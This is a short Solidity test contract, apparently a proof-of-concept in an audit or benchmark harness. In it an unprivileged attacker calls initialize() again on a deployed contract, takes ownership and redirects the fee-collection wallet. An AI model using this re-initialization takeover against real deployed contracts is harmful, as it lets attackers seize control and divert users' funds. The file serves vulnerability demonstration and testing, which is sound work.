// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L09b1_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Attempt to re-initialize from an unprivileged attacker after deployment/upgrade
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize failed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        // Confirm ownership by calling an onlyOwner setter
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(address(0x1234));
        assertEq(blueprint.feeCollectionWalletAddress(), address(0x1234), "onlyOwner call failed");
    }
}
